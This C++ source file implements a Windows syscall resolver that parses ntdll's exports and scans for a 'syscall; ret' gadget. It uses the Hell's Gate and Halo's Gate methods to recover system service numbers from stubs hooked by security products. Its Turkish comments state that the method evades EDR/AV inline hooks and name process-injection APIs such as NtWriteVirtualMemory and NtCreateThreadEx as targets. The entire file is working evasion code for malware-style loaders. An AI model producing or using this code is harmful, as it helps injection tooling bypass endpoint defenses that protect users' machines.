#include "SyscallResolver.hpp"
#include <cstring>
#include <algorithm>
#include <climits>
#include <stdexcept>

namespace SyscallLab {

    SyscallResolver& SyscallResolver::Instance() {
        static SyscallResolver instance;
        return instance;
    }

    bool SyscallResolver::Initialize() {
        if (m_ntdll) return true;

        m_ntdll = GetModuleHandleA("ntdll.dll");
        if (!m_ntdll) return false;

        if (!InitializeNtdll()) return false;
        if (!ParseExports())    return false;
        return true;
    }

    bool SyscallResolver::InitializeNtdll() {
        BYTE* base = reinterpret_cast<BYTE*>(m_ntdll);
        auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;

        auto nt = reinterpret_cast<PIMAGE_NT_HEADERS>(base + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE) return false;

        auto sec = IMAGE_FIRST_SECTION(nt);
        for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++sec) {
            if (strncmp(reinterpret_cast<const char*>(sec->Name), ".text", 5) != 0)
                continue;

            BYTE* start = base + sec->VirtualAddress;
            SIZE_T size = sec->Misc.VirtualSize;
            if (size < 16) return false;

            m_gadget = FindGadget(start, size);
            if (!m_gadget) return false;

            if (!BuildStubTable(start, size)) return false;
            return true;
        }
        return false;
    }

    PVOID SyscallResolver::FindGadget(BYTE* start, SIZE_T size) const {
        // 'syscall; ret' = 0F 05 C3
        for (SIZE_T i = 0; i + 3 <= size; ++i) {
            if (start[i] == 0x0F && start[i + 1] == 0x05 && start[i + 2] == 0xC3)
                return start + i;
        }
        return nullptr;
    }

    bool SyscallResolver::BuildStubTable(BYTE* start, SIZE_T size) {
        // Stub prolog: 4C 8B D1 B8 (mov r10, rcx; mov eax, imm32)
        for (SIZE_T i = 0; i + 8 <= size; ++i) {
            BYTE* p = start + i;
            if (p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8) {
                DWORD ssn = *reinterpret_cast<DWORD*>(p + 4);
                if (ssn < 0x1000) {
                    m_stubs.push_back({ reinterpret_cast<DWORD_PTR>(p), ssn });
                }
            }
        }
        std::sort(m_stubs.begin(), m_stubs.end(),
            [](const StubInfo& a, const StubInfo& b) { return a.addr < b.addr; });
        return !m_stubs.empty();
    }

    bool SyscallResolver::ParseExports() {
        BYTE* base = reinterpret_cast<BYTE*>(m_ntdll);
        auto dos = reinterpret_cast<PIMAGE_DOS_HEADER>(base);
        auto nt  = reinterpret_cast<PIMAGE_NT_HEADERS>(base + dos->e_lfanew);

        const auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
        if (dir.VirtualAddress == 0) return false;

        auto exp = reinterpret_cast<PIMAGE_EXPORT_DIRECTORY>(base + dir.VirtualAddress);
        auto names = reinterpret_cast<DWORD*>(base + exp->AddressOfNames);
        auto ords  = reinterpret_cast<WORD*>(base + exp->AddressOfNameOrdinals);
        auto funcs = reinterpret_cast<DWORD*>(base + exp->AddressOfFunctions);

        // ================= HOOK-BAGIMSIZ SSN COZUMLEME =================
        // Her Zw* export'u bir syscall stub'idir ve Nt* ile AYNI adrese isaret
        // eder. ntdll'de stub'lar bellekte SSN sirasina gore dizilidir; yani
        // Zw/Nt stub'larini ADRESE gore siralarsak sira numarasi = SSN olur.
        //
        // Bu yontem EDR/AV inline-hook'larindan ETKILENMEZ: hook stub'in ilk
        // byte'larini (mov r10,rcx; mov eax,ssn) degistirse bile export ADRESI
        // ayni kalir, dolayisiyla siralama ve SSN dogru kalir.
        //
        // Eski Hell's/Halo's Gate yaklasimi, hook'lu fonksiyonlarda (ozellikle
        // NtOpenProcess, NtWriteVirtualMemory, NtCreateThreadEx gibi surec/
        // enjeksiyon API'lerinde) SSN'i YANLIS cozuyor veya 0 donuyordu ->
        // IndirectSyscall::Invoke 0xC000000D (STATUS_INVALID_PARAMETER) donuyordu.
        struct Rec { std::string ntName; PVOID addr; bool hooked; };
        std::vector<Rec> recs;
        recs.reserve(600);

        for (DWORD i = 0; i < exp->NumberOfNames; ++i) {
            const char* name = reinterpret_cast<const char*>(base + names[i]);
            if (name[0] != 'Z' || name[1] != 'w') continue;   // sadece Zw*
            PVOID addr = base + funcs[ords[i]];
            BYTE* p = reinterpret_cast<BYTE*>(addr);
            bool hooked = !(p[0] == 0x4C && p[1] == 0x8B && p[2] == 0xD1 && p[3] == 0xB8);
            recs.push_back({ std::string("Nt") + (name + 2), addr, hooked });
        }
        if (recs.empty()) return false;

        std::sort(recs.begin(), recs.end(),
            [](const Rec& a, const Rec& b) {
                return reinterpret_cast<DWORD_PTR>(a.addr) <
                       reinterpret_cast<DWORD_PTR>(b.addr);
            });

        const size_t n = recs.size();
        for (size_t idx = 0; idx < n; ++idx) {
            DWORD ssn = 0;
            if (!recs[idx].hooked) {
                // Temiz stub: SSN'i dogrudan oku (en guvenilir).
                BYTE* p = reinterpret_cast<BYTE*>(recs[idx].addr);
                ssn = *reinterpret_cast<DWORD*>(p + 4);
                m_stats.hellsGateHits++;
            } else {
                // Hook'lu stub: en yakin TEMIZ komsuyu bul, SSN'i index farkiyla
                // kaydir. Stub'lar ardisik oldugu icin her index = +1 SSN.
                bool found = false;
                for (size_t d = 1; d < n && !found; ++d) {
                    if (idx >= d && !recs[idx - d].hooked) {
                        BYTE* p = reinterpret_cast<BYTE*>(recs[idx - d].addr);
                        DWORD baseSsn = *reinterpret_cast<DWORD*>(p + 4);
                        ssn = baseSsn + (DWORD)d;
                        found = true;
                    } else if (idx + d < n && !recs[idx + d].hooked) {
                        BYTE* p = reinterpret_cast<BYTE*>(recs[idx + d].addr);
                        DWORD baseSsn = *reinterpret_cast<DWORD*>(p + 4);
                        ssn = (baseSsn >= (DWORD)d) ? baseSsn - (DWORD)d : 0;
                        found = true;
                    }
                }
                if (found) m_stats.halosGateHits++;
                else       { m_stats.unresolved++; }
            }

            m_stats.totalNtExports++;
            if (ssn != 0 || !recs[idx].hooked) {
                m_table[recs[idx].ntName] = { ssn, recs[idx].addr, recs[idx].hooked };
            }
        }
        return !m_table.empty();
    }

    DWORD SyscallResolver::ResolveViaHalosGate(PVOID hookedStub) const {
        if (!hookedStub || m_stubs.empty()) return 0;

        DWORD_PTR target = reinterpret_cast<DWORD_PTR>(hookedStub);
        DWORD_PTR bestDist = SIZE_MAX;
        DWORD bestSSN = 0;
        bool neighborBefore = false;

        constexpr DWORD_PTR ALIGN = 32; // ntdll x64 stub araligi

        for (const auto& s : m_stubs) {
            if (s.addr == target) continue;

            DWORD_PTR dist = (s.addr > target)
                ? (s.addr - target) : (target - s.addr);

            if (dist == 0 || dist % ALIGN != 0) continue;
            if (dist >= bestDist) continue;

            bestDist = dist;
            bestSSN = s.ssn;
            neighborBefore = (s.addr < target);
        }

        if (bestDist == SIZE_MAX) return 0;

        DWORD offset = static_cast<DWORD>(bestDist / ALIGN);
        return neighborBefore
            ? (bestSSN + offset)
            : (bestSSN >= offset ? bestSSN - offset : 0);
    }

    DWORD SyscallResolver::Resolve(const std::string& name) const {
        auto it = m_table.find(name);
        return (it == m_table.end()) ? 0 : it->second.ssn;
    }

} // namespace SyscallLab